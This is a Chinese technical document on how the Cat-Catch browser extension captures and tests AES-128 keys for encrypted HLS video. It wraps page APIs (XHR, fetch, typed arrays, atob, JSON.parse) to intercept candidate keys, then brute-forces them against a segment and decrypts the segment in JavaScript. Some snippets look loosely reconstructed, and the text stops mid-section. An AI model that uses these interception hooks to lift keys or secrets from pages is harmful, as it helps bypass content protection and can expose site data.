# Cat-Catch 真实密钥（Real Key）获取技术文档

## 📋 目录
1. [概述](#概述)
2. [密钥获取核心机制](#密钥获取核心机制)
3. [智能密钥搜索算法](#智能密钥搜索算法)
4. [AES解密实现](#aes解密实现)
5. [密钥格式支持](#密钥格式支持)
6. [技术原理详解](#技术原理详解)
7. [最佳实践](#最佳实践)

---

## 概述

Cat-Catch 是一个浏览器扩展，专注于从加密的视频流（特别是HLS/M3U8）中提取和管理解密密钥。本文档详细说明了该项目中获取"真实密钥"的所有技术方法。

### 什么是"真实密钥"（Real Key）？

在视频流加密场景中，网页可能：
- 从多个来源加载密钥
- 生成多个疑似密钥
- 动态计算密钥

"真实密钥"是指**能够成功解密视频切片的唯一有效密钥**。

---

## 密钥获取核心机制

### 1. 被动获取：从M3U8文件自动提取

**实现文件**: `js/m3u8.js` (第566-593行)

#### 工作原理
```javascript
// 1. 解析M3U8文件中的 #EXT-X-KEY 标签
// 2. 提取密钥URI
// 3. 自动下载16字节密钥

if (data.fragments[i].encrypted && data.fragments[i].decryptdata) {
    isEncrypted = true;

    // 动态属性：按需获取密钥内容
    Object.defineProperty(data.fragments[i].decryptdata, "keyContent", {
        get: function () { return keyContent.get(this.uri); },
        configurable: true
    });

    // 如果密钥不存在，触发下载
    if (!keyContent.get(data.fragments[i].decryptdata.uri)) {
        keyContent.set(data.fragments[i].decryptdata.uri, true);

        // 核心：从URI下载密钥
        fetch(data.fragments[i].decryptdata.uri)
            .then(response => response.arrayBuffer())
            .then(function (buffer) {
                if (buffer.byteLength == 16) {
                    keyContent.set(data.fragments[i].decryptdata.uri, buffer);
                    showKeyInfo(buffer, data.fragments[i].decryptdata, i);
                    autoMerge();
                    return;
                }
                showKeyInfo(false, data.fragments[i].decryptdata, i);
            })
    }
}
```

#### 关键特性
- ✅ 自动识别AES-128加密
- ✅ 支持相对路径和绝对路径URI
- ✅ 验证密钥长度（必须16字节）
- ✅ 去重存储（使用Map）

---

### 2. 主动拦截：JavaScript API代理系统

**实现文件**: `catch-script/search.js`

这是最强大的密钥捕获系统，通过代理原生JavaScript API拦截所有可能的密钥操作。

#### 2.1 网络请求拦截

##### A. XMLHttpRequest 拦截
**位置**: `search.js` 第126-204行

```javascript
// 代理原生 XMLHttpRequest
const _XMLHttpRequestOpen = XMLHttpRequest.prototype.open;
const _XMLHttpRequestSend = XMLHttpRequest.prototype.send;

XMLHttpRequest.prototype.open = function (method) {
    this.addEventListener("readystatechange", function (event) {
        if (this.readyState !== 4) return;

        // 检测 ArrayBuffer 响应
        if (this.responseType === "arraybuffer" && this.response?.byteLength) {
            // 捕获16字节或32字节的密钥
            if (this.response.byteLength === 16 || this.response.byteLength === 32) {
                postData({
                    action: "catCatchAddKey",
                    key: this.response,
                    href: location.href,
                    ext: "key"
                });
            }
        }

        // 检测JSON响应中的密钥
        if (this.responseType === "json" && this.response) {
            findMedia(this.response);
        }

        // 检测文本响应（Base64编码）
        if (this.responseType === "text" && this.responseText) {
            const base64Pattern = /^[A-Za-z0-9+/]{22}==$/;
            if (base64Pattern.test(this.responseText.trim())) {
                postData({
                    action: "catCatchAddKey",
                    key: this.responseText,
                    href: location.href,
                    ext: "base64Key"
                });
            }
        }
    });

    return _XMLHttpRequestOpen.apply(this, arguments);
};
```

**捕获场景**:
- ✅ AJAX请求返回16字节二进制密钥
- ✅ AJAX请求返回32字节密钥（双倍扩展）
- ✅ JSON响应中嵌入的密钥数组
- ✅ Base64编码的文本密钥

##### B. Fetch API 拦截
**位置**: `search.js` 第210-255行

```javascript
const _fetch = fetch;

fetch = async function (input, init) {
    // 克隆响应以允许多次读取
    const _response = await _fetch.apply(this, arguments);
    const response = _response.clone();

    try {
        // 尝试读取为 ArrayBuffer
        const arrayBuffer = await response.arrayBuffer();

        // 捕获16字节密钥
        if (arrayBuffer.byteLength == 16) {
            postData({
                action: "catCatchAddKey",
                key: arrayBuffer,
                href: location.href,
                ext: "key"
            });
            return _response;
        }

        // 尝试读取为文本（Base64）
        const text = await _response.clone().text();
        if (text.length == 24 && text.slice(-2) == "==") {
            postData({
                action: "catCatchAddKey",
                key: text,
                href: location.href,
                ext: "base64Key"
            });
        }
    } catch (error) {
        // 忽略非二进制响应
    }

    return _response;
};
```

**捕获场景**:
- ✅ 现代 fetch() 调用获取密钥
- ✅ 同时支持二进制和Base64格式
- ✅ 不干扰正常响应处理

---

#### 2.2 类型化数组拦截

##### A. Uint8Array 代理
**位置**: `search.js` 第486-524行

```javascript
const _Uint8Array = Uint8Array;

Uint8Array = new Proxy(_Uint8Array, {
    construct(target, args) {
        const instance = new target(...args);

        // 检测16字节数组创建
        if (instance.buffer.byteLength === 16) {
            // 验证不是全零密钥
            const allZero = Array.from(instance).every(byte => byte === 0);
            if (!allZero) {
                postData({
                    action: "catCatchAddKey",
                    key: instance.buffer,
                    href: location.href,
                    ext: "key"
                });
            }
        }

        return instance;
    }
});

// 同样代理 subarray 方法
_Uint8Array.prototype.subarray = function () {
    const result = _Uint8ArraySubarray.apply(this, arguments);
    if (result.byteLength === 16) {
        postData({
            action: "catCatchAddKey",
            key: result.buffer,
            href: location.href,
            ext: "key"
        });
    }
    return result;
};
```

##### B. Uint16Array / Uint32Array 代理
**位置**: `search.js` 第527-570行

```javascript
const _Uint16Array = Uint16Array;

Uint16Array = new Proxy(_Uint16Array, {
    construct(target, args) {
        const instance = new target(...args);

        // 8个16位整数 = 16字节
        if (instance.length === 8) {
            // 转换为 Uint8Array 进行验证
            const uint8 = new _Uint8Array(instance.buffer);
            postData({
                action: "catCatchAddKey",
                key: uint8.buffer,
                href: location.href,
                ext: "key"
            });
        }

        return instance;
    }
});

// Uint32Array: 4个32位整数 = 16字节
Uint32Array = new Proxy(_Uint32Array, {
    construct(target, args) {
        const instance = new target(...args);

        if (instance.length === 4) {
            const uint8 = new _Uint8Array(instance.buffer);
            postData({
                action: "catCatchAddKey",
                key: uint8.buffer,
                href: location.href,
                ext: "key"
            });
        }

        return instance;
    }
});
```

**捕获场景**:
- ✅ 密钥以Uint8Array形式创建（最常见）
- ✅ 密钥以Uint16Array形式创建
- ✅ 密钥以Uint32Array形式创建
- ✅ subarray/slice操作提取16字节

---

#### 2.3 DataView 拦截（高级场景）

**位置**: `search.js` 第399-437行

```javascript
const _DataView = DataView;

DataView = function () {
    const instance = new _DataView(...arguments);

    // 场景1：直接创建16字节 DataView
    if (instance.byteLength === 16 && instance.buffer.byteLength === 16) {
        postData({
            action: "catCatchAddKey",
            key: instance.buffer,
            href: location.href,
            ext: "key"
        });
    }

    // 场景2：从扩展数组中提取（重复扩展检测）
    // 某些实现会将16字节密钥重复扩展为32、128或256字节
    if ([256, 128, 32].includes(instance.byteLength)) {
        const realKey = isRepeatedExpansion(instance.buffer, 16);
        if (realKey) {
            postData({
                action: "catCatchAddKey",
                key: realKey,
                href: location.href,
                ext: "key"
            });
        }
    }

    return instance;
};

// 重复扩展检测函数
function isRepeatedExpansion(buffer, segmentSize) {
    const view = new _Uint8Array(buffer);
    const firstSegment = view.slice(0, segmentSize);

    // 检查是否所有段都相同
    for (let i = segmentSize; i < view.length; i += segmentSize) {
        const segment = view.slice(i, i + segmentSize);
        if (!arraysEqual(firstSegment, segment)) {
            return null;
        }
    }

    return firstSegment.buffer;
}
```

**捕获场景**:
- ✅ DataView操作16字节缓冲区
- ✅ 从重复扩展的数组中提取真实密钥（反混淆）
- ✅ 处理256/128/32字节的重复模式

---

#### 2.4 Base64 编码拦截

**位置**: `search.js` 第301-334行

```javascript
const _btoa = btoa;
const _atob = atob;

// 拦截 btoa (编码)
btoa = function (data) {
    const base64 = _btoa.apply(this, arguments);

    // 16字节编码为24字符Base64，末尾必定是 ==
    if (base64.length == 24 && base64.substring(22, 24) == "==") {
        postData({
            action: "catCatchAddKey",
            key: base64,
            href: location.href,
            ext: "base64Key"
        });
    }

    return base64;
};

// 拦截 atob (解码)
atob = function (base64) {
    const decoded = _atob.apply(this, arguments);

    // 检查解码后是否为16字节
    if (decoded.length === 16) {
        // 转换为 ArrayBuffer
        const buffer = new _Uint8Array(16);
        for (let i = 0; i < 16; i++) {
            buffer[i] = decoded.charCodeAt(i);
        }

        postData({
            action: "catCatchAddKey",
            key: buffer.buffer,
            href: location.href,
            ext: "key"
        });
    }

    return decoded;
};
```

**捕获场景**:
- ✅ JavaScript代码对密钥进行Base64编码时捕获
- ✅ Base64解码16字节数据时捕获
- ✅ 自动识别24字符 + `==` 结尾的模式

---

#### 2.5 JSON 解析拦截

**位置**: `search.js` 第52-122行

```javascript
const _JSONparse = JSON.parse;

JSON.parse = function () {
    let data = _JSONparse.apply(this, arguments);

    // 递归查找密钥
    findMedia(data);

    return data;
};

function findMedia(data) {
    if (!data || typeof data !== 'object') return;

    // 检测数组格式的密钥
    if (data instanceof Array && data.length == 16) {
        // 验证是否为有效密钥：所有元素是0-255的数字
        const isKey = data.every(function (value) {
            return typeof value == 'number' && value >= 0 && value <= 255;
        });

        if (isKey) {
            // 转换为 ArrayBuffer
            const buffer = new _Uint8Array(data);
            postData({
                action: "catCatchAddKey",
                key: buffer.buffer,
                href: location.href,
                ext: "key"
            });
        }
    }

    // 检测十六进制字符串密钥
    if (typeof data === 'string' && data.length === 32) {
        const hexPattern = /^[0-9a-fA-F]{32}$/;
        if (hexPattern.test(data)) {
            postData({
                action: "catCatchAddKey",
                key: data,
                href: location.href,
                ext: "hexKey"
            });
        }
    }

    // 检测Base64密钥
    if (typeof data === 'string' && data.length === 24 && data.slice(-2) === '==') {
        postData({
            action: "catCatchAddKey",
            key: data,
            href: location.href,
            ext: "base64Key"
        });
    }

    // 递归处理对象和数组
    if (data instanceof Array) {
        data.forEach(item => findMedia(item));
    } else if (typeof data === 'object') {
        Object.values(data).forEach(value => findMedia(value));
    }
}
```

**捕获场景**:
- ✅ JSON中的16元素数字数组 `[12, 34, 56, ...]`
- ✅ JSON中的32字符十六进制字符串
- ✅ JSON中的24字符Base64字符串
- ✅ 深度递归查找嵌套JSON

---

#### 2.6 Array.slice 拦截（切片操作）

**位置**: `search.js` 第262-299行

```javascript
const _ArraySlice = Array.prototype.slice;

Array.prototype.slice = function () {
    const result = _ArraySlice.apply(this, arguments);

    // 检测从32字节数组切片16字节的操作
    if (this.length === 32 && result.length === 16) {
        // 验证是否为有效密钥
        const isKey = result.every(function (value) {
            return typeof value == 'number' && value >= 0 && value <= 255;
        });

        if (isKey) {
            const buffer = new _Uint8Array(result);
            postData({
                action: "catCatchAddKey",
                key: buffer.buffer,
                href: location.href,
                ext: "key"
            });
        }
    }

    return result;
};
```

**捕获场景**:
- ✅ 从32字节数组切片16字节（常见的密钥提取方式）
- ✅ 处理双倍扩展密钥

---

### 3. 密钥来源通道总结表

| 序号 | 拦截目标 | 文件位置 | 密钥格式 | 捕获时机 |
|-----|---------|---------|---------|---------|
| 1 | M3U8 URI | `m3u8.js:578` | ArrayBuffer(16) | 解析M3U8时自动下载 |
| 2 | XMLHttpRequest | `search.js:138` | ArrayBuffer(16/32) | readystatechange事件 |
| 3 | Fetch API | `search.js:224` | ArrayBuffer(16) | Promise resolved |
| 4 | Uint8Array | `search.js:506` | ArrayBuffer(16) | 构造函数调用 |
| 5 | Uint8Array.subarray | `search.js:520` | ArrayBuffer(16) | subarray方法调用 |
| 6 | Uint16Array | `search.js:544` | ArrayBuffer(16) | 构造函数调用 |
| 7 | Uint32Array | `search.js:562` | ArrayBuffer(16) | 构造函数调用 |
| 8 | DataView | `search.js:413` | ArrayBuffer(16) | 构造函数调用 |
| 9 | DataView (扩展) | `search.js:421` | ArrayBuffer(256/128/32) | 重复扩展检测 |
| 10 | btoa | `search.js:306` | Base64 String(24) | Base64编码时 |
| 11 | atob | `search.js:318` | String → ArrayBuffer | Base64解码时 |
| 12 | JSON.parse (数组) | `search.js:67` | Array[16] | JSON解析时 |
| 13 | JSON.parse (Hex) | `search.js:78` | Hex String(32) | JSON解析时 |
| 14 | JSON.parse (Base64) | `search.js:85` | Base64 String(24) | JSON解析时 |
| 15 | Array.slice | `search.js:275` | Array[16] | 从32字节切片 |
| 16 | 用户输入 | `m3u8.js:1046` | 多种格式 | 手动输入 |
| 17 | TabId获取 | `m3u8.js:674` | Set | 从源页面获取 |

---

## 智能密钥搜索算法

### "搜索真实密钥" 功能

**实现文件**: `js/m3u8.js` 第1173-1256行

当存在多个疑似密钥时，该算法通过实际解密测试找到真正有效的密钥。

#### 算法流程

```javascript
$("#searchingForRealKey").click(function () {
    // 步骤1: 收集所有疑似密钥
    const keys = $('#maybeKey option').map(function () {
        return $(this).val(); // Base64格式
    }).get();

    if (keys.length === 0) {
        alert(i18n.noKeyToSearch);
        return;
    }

    // 步骤2: 初始化解密器
    const decryptor = new AESDecryptor();

    // 步骤3: 下载第一个视频切片作为测试样本
    const testUrl = _fragments[0].url;
    $("#searchingForRealKey").html(i18n.searching);

    fetch(testUrl)
        .then(response => response.arrayBuffer())
        .then(function (encryptedBuffer) {

            // 步骤4: 检查是否已经是未加密的
            if (check(encryptedBuffer)) {
                alert(i18n.noKeyIsRequired);
                $("#searchingForRealKey").html(i18n.searchForRealKey);
                return;
            }

            // 步骤5: 准备IV（初始化向量）
            let iv;
            if (_fragments[0].decryptdata?.iv) {
                iv = _fragments[0].decryptdata.iv;
            } else {
                // 默认IV：前15字节为0，最后1字节为序号
                iv = new Uint8Array([0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, _fragments[0].sn]);
            }

            // 步骤6: 遍历所有密钥进行解密测试
            for (let i = 0; i < keys.length; i++) {
                try {
                    // 6.1 加载密钥
                    const keyBuffer = Base64ToArrayBuffer(keys[i]);
                    decryptor.expandKey(keyBuffer);

                    // 6.2 解密测试
                    const decryptedBuffer = decryptor.decrypt(
                        encryptedBuffer,
                        0,
                        iv.buffer,
                        true  // 移除PKCS7填充
                    );

                    // 6.3 验证解密后的数据
                    if (check(decryptedBuffer)) {
                        // ✅ 找到正确密钥！
                        $("#customKey").val(keys[i]);
                        $("#searchingForRealKey").html(i18n.realKeyFound);
                        alert(i18n.realKeyFound);
                        return;
                    }

                } catch (error) {
                    // 解密失败，继续尝试下一个密钥
                    console.log(`密钥 ${i+1} 测试失败:`, error);
                }
            }

            // 步骤7: 所有密钥都失败
            $("#searchingForRealKey").html(i18n.realKeyNotFound);
            alert(i18n.realKeyNotFound);
        })
        .catch(error => {
            console.error('下载测试切片失败:', error);
            $("#searchingForRealKey").html(i18n.searchForRealKey);
        });
});
```

---

### 解密验证函数（check）

**位置**: `m3u8.js` 第1191-1224行

该函数通过检测文件头部魔数判断解密是否成功：

```javascript
function check(buffer) {
    const view = new DataView(buffer);

    // 1. 检测 fmp4 格式 (ISO BMFF)
    // Magic: "ftyp" at offset 4
    if (buffer.byteLength >= 8) {
        const ftyp = String.fromCharCode(
            view.getUint8(4),
            view.getUint8(5),
            view.getUint8(6),
            view.getUint8(7)
        );
        if (ftyp === 'ftyp') return true;
    }

    // 2. 检测 moof 格式 (ISO BMFF fragments)
    if (buffer.byteLength >= 8) {
        const moof = String.fromCharCode(
            view.getUint8(4),
            view.getUint8(5),
            view.getUint8(6),
            view.getUint8(7)
        );
        if (moof === 'moof') return true;
    }

    // 3. 检测 WebM 格式
    // Magic: 0x1A 0x45 0xDF 0xA3
    if (buffer.byteLength >= 4) {
        if (view.getUint8(0) === 0x1A &&
            view.getUint8(1) === 0x45 &&
            view.getUint8(2) === 0xDF &&
            view.getUint8(3) === 0xA3) {
            return true;
        }
    }

    // 4. 检测 MP3 格式
    // ID3 tag: "ID3"
    if (buffer.byteLength >= 3) {
        const id3 = String.fromCharCode(
            view.getUint8(0),
            view.getUint8(1),
            view.getUint8(2)
        );
        if (id3 === 'ID3') return true;
    }
    // MPEG audio frame sync: 0xFF 0xFx
    if (buffer.byteLength >= 2) {
        if (view.getUint8(0) === 0xFF &&
            (view.getUint8(1) & 0xE0) === 0xE0) {
            return true;
        }
    }

    // 5. 检测 AAC 格式
    // ADTS header: 0xFF 0xFx
    if (buffer.byteLength >= 2) {
        if (view.getUint8(0) === 0xFF &&
            (view.getUint8(1) & 0xF0) === 0xF0) {
            return true;
        }
    }

    // 6. 检测 MPEG-TS 格式
    // Sync byte: 0x47
    if (buffer.byteLength >= 188) {
        if (view.getUint8(0) === 0x47) {
            // 验证多个包都有同步字节
            if (buffer.byteLength >= 188 * 2 && view.getUint8(188) === 0x47) {
                return true;
            }
            if (buffer.byteLength >= 188 && view.getUint8(0) === 0x47) {
                return true;
            }
        }
    }

    return false;
}
```

**支持的格式检测**:
| 格式 | 魔数 | 偏移量 | 说明 |
|------|------|--------|------|
| fmp4 | `ftyp` | 4 | ISO BMFF容器 |
| moof | `moof` | 4 | ISO BMFF片段 |
| WebM | `1A 45 DF A3` | 0 | WebM/Matroska |
| MP3 | `ID3` 或 `FF Fx` | 0 | MP3音频 |
| AAC | `FF Fx` | 0 | AAC音频 (ADTS) |
| MPEG-TS | `47` | 0, 188, ... | MPEG传输流 |

---

### 算法优势

1. **实战验证**: 不依赖元数据，通过实际解密测试
2. **格式无关**: 支持多种视频/音频容器格式
3. **快速测试**: 只下载第一个切片，节省带宽
4. **错误容忍**: 单个密钥失败不影响后续测试
5. **用户友好**: 自动填充找到的正确密钥

---

## AES解密实现

### AES-128-CBC 解密器

**实现文件**: `lib/m3u8-decrypt.js`

这是一个纯JavaScript实现的AES-128解密器，用于解密视频切片。

#### 核心类结构

```javascript
class AESDecryptor {
    constructor() {
        this.rcon = [0x0, 0x1, 0x2, 0x4, 0x8, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36];
        this.subMix = [[], [], [], []];
        this.invSubMix = [[], [], [], []];
        this.sBox = [];
        this.invSBox = [];
        this.key = null;
        this.keySize = null;
        this.invKeySchedule = null;

        this.initTable();
    }

    // 1. 初始化查找表
    initTable() { ... }

    // 2. 密钥扩展
    expandKey(keyBuffer) { ... }

    // 3. 解密数据
    decrypt(inputArrayBuffer, offset, aesIV, removePKCS7Padding) { ... }

    // 4. 移除PKCS7填充
    removePadding(buffer) { ... }
}
```

---

#### 1. 密钥扩展 (Key Expansion)

**位置**: `m3u8-decrypt.js` 第95-171行

```javascript
expandKey(keyBuffer) {
    // 转换为32位整数数组
    this.key = this.uint8ArrayToUint32Array_(new Uint8Array(keyBuffer));
    this.keySize = this.key.length;

    if (this.keySize !== 4) {
        throw new Error('只支持128位密钥');
    }

    this.invKeySchedule = [];
    const keySchedule = [];
    const nRounds = this.keySize + 6;  // AES-128: 10轮
    const ksRows = (nRounds + 1) * 4;   // 44个32位字

    // Rijndael密钥扩展算法
    for (let ksRow = 0; ksRow < ksRows; ksRow++) {
        if (ksRow < this.keySize) {
            // 前4个字直接来自原始密钥
            keySchedule[ksRow] = this.key[ksRow];
        } else {
            let temp = keySchedule[ksRow - 1];

            if (ksRow % this.keySize === 0) {
                // 每4个字进行特殊处理
                // 1. RotWord: 循环左移
                temp = (temp << 8) | (temp >>> 24);

                // 2. SubWord: S盒替换
                temp = (this.sBox[temp >>> 24] << 24) |
                       (this.sBox[(temp >>> 16) & 0xff] << 16) |
                       (this.sBox[(temp >>> 8) & 0xff] << 8) |
                       this.sBox[temp & 0xff];

                // 3. XOR轮常量
                temp ^= this.rcon[ksRow / this.keySize] << 24;
            }

            keySchedule[ksRow] = keySchedule[ksRow - this.keySize] ^ temp;
        }
    }

    // 生成逆密钥表（用于解密）
    for (let invKsRow = 0; invKsRow < ksRows; invKsRow++) {
        const ksRow = ksRows - invKsRow;

        if (invKsRow % 4 === 0) {
            this.invKeySchedule[invKsRow] = keySchedule[ksRow];
        } else {
            const temp = keySchedule[ksRow - 1];

            // InvMixColumns 变换
            this.invKeySchedule[invKsRow] =
                this.invSubMix[0][this.sBox[temp >>> 24]] ^
                this.invSubMix[1][this.sBox[(temp >>> 16) & 0xff]] ^
                this.invSubMix[2][this.sBox[(temp >>> 8) & 0xff]] ^
                this.invSubMix[3][this.sBox[temp & 0xff]];
        }
    }
}
```

---

#### 2. CBC模式解密

**位置**: `m3u8-decrypt.js` 第181-285行

```javascript
decrypt(inputArrayBuffer, offset, aesIV, removePKCS7Padding) {
    // 转换输入
    const inputInt32 = this.uint8ArrayToUint32Array_(
        new Uint8Array(inputArrayBuffer, offset)
    );

    const nRounds = this.keySize + 6;
    const invKeySchedule = this.invKeySchedule;
    const initVector = this.uint8ArrayToUint32Array_(aesIV);

    // 输出缓冲区
    const outputInt32 = new Int32Array(inputInt32.length);

    // CBC模式：逐块解密
    for (let block = 0; block < inputInt32.length; block += 4) {
        // 读取密文块（4个32位字 = 128位）
        let s0 = inputInt32[block];
        let s1 = inputInt32[block + 1];
        let s2 = inputInt32[block + 2];
        let s3 = inputInt32[block + 3];

        // 保存原始密文（用于CBC链接）
        const ciphertext = [s0, s1, s2, s3];

        // AddRoundKey (第10轮)
        s0 ^= invKeySchedule[0];
        s1 ^= invKeySchedule[1];
        s2 ^= invKeySchedule[2];
        s3 ^= invKeySchedule[3];

        // 9轮解密
        for (let round = 1; round < nRounds; round++) {
            const keyShift = round * 4;

            // InvShiftRows + InvSubBytes + InvMixColumns
            const t0 = this.invSubMix[0][s0 >>> 24] ^
                       this.invSubMix[1][(s3 >>> 16) & 0xff] ^
                       this.invSubMix[2][(s2 >>> 8) & 0xff] ^
                       this.invSubMix[3][s1 & 0xff] ^
                       invKeySchedule[keyShift];

            const t1 = this.invSubMix[0][s1 >>> 24] ^
                       this.invSubMix[1][(s0 >>> 16) & 0xff] ^
                       this.invSubMix[2][(s3 >>> 8) & 0xff] ^
                       this.invSubMix[3][s2 & 0xff] ^
                       invKeySchedule[keyShift + 1];

            const t2 = this.invSubMix[0][s2 >>> 24] ^
                       this.invSubMix[1][(s1 >>> 16) & 0xff] ^
                       this.invSubMix[2][(s0 >>> 8) & 0xff] ^
                       this.invSubMix[3][s3 & 0xff] ^
                       invKeySchedule[keyShift + 2];

            const t3 = this.invSubMix[0][s3 >>> 24] ^
                       this.invSubMix[1][(s2 >>> 16) & 0xff] ^
                       this.invSubMix[2][(s1 >>> 8) & 0xff] ^
                       this.invSubMix[3][s0 & 0xff] ^
                       invKeySchedule[keyShift + 3];

            s0 = t0; s1 = t1; s2 = t2; s3 = t3;
        }

        // 最后一轮（无MixColumns）
        const keyShift = nRounds * 4;

        let plaintext0 =
            (this.invSBox[s0 >>> 24] << 24) ^
            (this.invSBox[(s3 >>> 16) & 0xff] << 16) ^
            (this.invSBox[(s2 >>> 8) & 0xff] << 8) ^
            this.invSBox[s1 & 0xff] ^
            invKeySchedule[keyShift];

        let plaintext1 =
            (this.invSBox[s1 >>> 24] << 24) ^
            (this.invSBox[(s0 >>> 16) & 0xff] << 16) ^
            (this.invSBox[(s3 >>> 8) & 0xff] << 8) ^
            this.invSBox[s2 & 0xff] ^
            invKeySchedule[keyShift + 1];

        let plaintext2 =
            (this.invSBox[s2 >>> 24] << 24) ^
            (this.invSBox[(s1 >>> 16) & 0xff] << 16) ^
            (this.invSBox[(s0 >>> 8) & 0xff] << 8) ^
            this.invSBox[s3 & 0xff] ^
            invKeySchedule[keyShift + 2];

        let plaintext3 =
            (this.invSBox[s3 >>> 24] << 24) ^
            (this.invSBox[(s2 >>> 16) & 0xff] << 16) ^
            (this.invSBox[(s1 >>> 8) & 0xff] << 8) ^
            this.invSBox[s0 & 0xff] ^
            invKeySchedule[keyShift + 3];

        // CBC模式：明文 = 解密结果 XOR 上一个密文块（或IV）
        if (block === 0) {
            // 第一块使用IV
            plaintext0 ^= initVector[0];
            plaintext1 ^= initVector[1];
            plaintext2 ^= initVector[2];
            plaintext3 ^= initVector[3];
        } else {
            // 后续块使用上一个密文块
            plaintext0 ^= inputInt32[block - 4];
            plaintext1 ^= inputInt32[block - 3];
            plaintext2 ^= inputInt32[block - 2];
            plaintext3 ^= inputInt32[block - 1];
        }

        // 写入输出
        outputInt32[block] = plaintext0;
        outputInt32[block + 1] = plaintext1;
        outputInt32[block + 2] = plaintext2;
        outputInt32[block + 3] = plaintext3;
    }

    // 移除PKCS7填充
    return removePKCS7Padding ?
        this.removePadding(outputInt32.buffer) :
        outputInt32.buffer;
}
```

---

#### 3. PKCS7 填充移除

**位置**: `m3u8-decrypt.js` 第287-305行

```javascript
removePadding(buffer) {
    const view = new DataView(buffer);
    const paddingLength = view.getUint8(buffer.byteLength - 1);

    // 验证填充
    if (paddingLength > 0 && paddingLength <= 16) {
        // 检查所有填充字节是否相同
        for (let i = 0; i < paddingLength; i++) {
            const paddingByte = view.getUint8(buffer.byteLength - 1 - i);
            if (paddingByte !== paddingLength) {
                // 无效填充，返回原始数据
                return buffer;
            }
        }

        // 移除填充
        return buffer.slice(0, buffer.byteLength - paddingLength);
    }

    return buffer;
}
```

---

### 解密流程集成

**位置**: `js/m3u8.js` 第1277-1312行

```javascript
// 设置解密回调
down.setDecrypt(function (buffer, fragment) {
    return new Promise(function (resolve, reject) {
        // 条件1: 跳过解密
        if (skipDecrypt || recorder || !fragment.encrypted || !fragment.decryptdata) {
            resolve(buffer);
            return;
        }

        try {
            // 步骤1: 扩展密钥
            decryptor.expandKey(fragment.decryptdata.keyContent);

            // 步骤2: 准备IV
            let iv;
            if (fragment.decryptdata.iv) {
                iv = fragment.decryptdata.iv;
            } else {
                // 默认IV：使用切片序号作为最后一个字节
                iv = new Uint8Array([0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, fragment.sn]);
            }

            // 步骤3: 解密
            buffer = decryptor.decrypt(buffer, 0, iv.buffer, true);

            // 步骤4: 返回明文
            resolve(buffer);

        } catch (e) {
            // 解密失败
            $progress.html(i18n.decryptionError + e);
            down.stop();
            reject(e);
            return;
        }
    });
});
```

---

## 密钥格式支持

### 支持的密钥格式

Cat-Catch支持多种密钥输入格式，自动识别和转换。

#### 1. 十六进制格式（Hex String）

**格式**: 32个十六进制字符 (0-9, a-f, A-F)

**示例**:
```
0123456789abcdef0123456789abcdef
```

**转换代码** (`js/function.js`):
```javascript
function HexStringToArrayBuffer(hexString) {
    // 移除空格
    hexString = hexString.replace(/\s/g, '');

    // 验证格式
    if (!/^[0-9a-fA-F]{32}$/.test(hexString)) {
        throw new Error('无效的十六进制密钥格式');
    }

    const buffer = new ArrayBuffer(16);
    const view = new Uint8Array(buffer);

    for (let i = 0; i < 16; i++) {
        const byte = hexString.substr(i * 2, 2);
        view[i] = parseInt(byte, 16);
    }

    return buffer;
}

function isHexKey(key) {
    return /^[0-9a-fA-F]{32}$/.test(key.replace(/\s/g, ''));
}
```

---

#### 2. Base64 格式

**格式**: 24个字符，末尾必须是 `==`

**示例**:
```
ASNFZ4mrze8BI0VniavN7w==
```

**转换代码** (`js/function.js`):
```javascript
function Base64ToArrayBuffer(base64) {
    // 验证格式
    if (base64.length !== 24 || base64.slice(-2) !== '==') {
        throw new Error('无效的Base64密钥格式');
    }

    // 使用原生 atob 解码
    const binaryString = atob(base64);

    const buffer = new ArrayBuffer(16);
    const view = new Uint8Array(buffer);

    for (let i = 0; i < 16; i++) {
        view[i] = binaryString.charCodeAt(i);
    }

    return buffer;
}
```

---

#### 3. HTTP URL 格式

**格式**: `http://` 或 `https://` 开头的URL

**示例**:
```
https://example.com/keys/key.key
https://cdn.example.com/enc.key
```

**处理代码** (`js/m3u8.js` 第1046-1095行):
```javascript
let customKey = $("#customKey").val().trim();

if (/^http[s]*:\/\/.+/i.test(customKey)) {
    // 从URL下载密钥
    await $.ajax({
        url: customKey,
        xhrFields: {
            responseType: "arraybuffer"  // 请求二进制数据
        },
        crossDomain: true  // 允许跨域
    }).done(function (responseData) {
        // 验证长度
        if (responseData.byteLength !== 16) {
            throw new Error(`密钥长度错误: ${responseData.byteLength} 字节`);
        }
        customKey = responseData;
    }).fail(function (error) {
        alert('下载密钥失败: ' + error.statusText);
        throw error;
    });
}
```

---

#### 4. ArrayBuffer / Uint8Array 格式

**格式**: 16字节的二进制数据

**示例**:
```javascript
const key = new Uint8Array([
    0x01, 0x23, 0x45, 0x67, 0x89, 0xab, 0xcd, 0xef,
    0x01, 0x23, 0x45, 0x67, 0x89, 0xab, 0xcd, 0xef
]);
```

**直接使用**: 无需转换，直接传给解密器

---

#### 5. 数字数组格式（JSON）

**格式**: 16个0-255的数字

**示例**:
```json
[1, 35, 69, 103, 137, 171, 205, 239, 1, 35, 69, 103, 137, 171, 205, 239]
```

**转换代码**:
```javascript
function arrayToArrayBuffer(array) {
    // 验证
    if (array.length !== 16) {
        throw new Error('密钥数组长度必须为16');
    }

    if (!array.every(v => typeof v === 'number' && v >= 0 && v <= 255)) {
        throw new Error('密钥数组元素必须是0-255的数字');
    }

    const buffer = new Uint8Array(array);
    return buffer.buffer;
}
```

---

### 自动格式检测

**位置**: `js/m3u8.js` 第1046-1095行

```javascript
function processCustomKey(input) {
    input = input.trim();

    // 检测1: 十六进制 (32字符)
    if (/^[0-9a-fA-F]{32}$/.test(input)) {
        return HexStringToArrayBuffer(input);
    }

    // 检测2: Base64 (24字符 + ==)
    if (input.length === 24 && input.slice(-2) === '==') {
        return Base64ToArrayBuffer(input);
    }

    // 检测3: HTTP URL
    if (/^http[s]?:\/\/.+/i.test(input)) {
        return downloadKeyFromURL(input);
    }

    // 检测4: JSON数组 (尝试解析)
    if (input.startsWith('[') && input.endsWith(']')) {
        try {
            const array = JSON.parse(input);
            if (Array.isArray(array) && array.length === 16) {
                return arrayToArrayBuffer(array);
            }
        } catch (e) {
            // 不是有效JSON
        }
    }

    throw new Error('无法识别的密钥格式');
}
```

---

### 密钥格式转换工具

```javascript
// ArrayBuffer → Hex String
function arrayBufferToHex(buffer) {
    const view = new Uint8Array(buffer);
    return Array.from(view)
        .map(b => b.toString(16).padStart(2, '0'))
        .join('');
}

// ArrayBuffer → Base64
